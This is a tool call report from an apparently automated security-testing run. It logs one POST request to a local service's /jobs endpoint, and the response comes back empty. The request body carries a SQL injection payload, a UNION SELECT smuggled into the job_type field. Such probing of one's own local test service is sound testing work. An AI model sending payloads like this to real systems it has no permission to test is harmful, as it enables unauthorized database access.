# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQchVBVC8HxKwGEBGk3WGwdJsi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" UNION SELECT 1,2,3,4 -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (269 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"job_type": "\" UNION SELECT 1,2,3,4 -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 389ns, connect: 249.898µs, server: 2.198592ms, total: 2.760439ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:269] saved to /home/djx/yakit-projects/temp/http-request-2105217072.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-3847112128.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:12:31 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
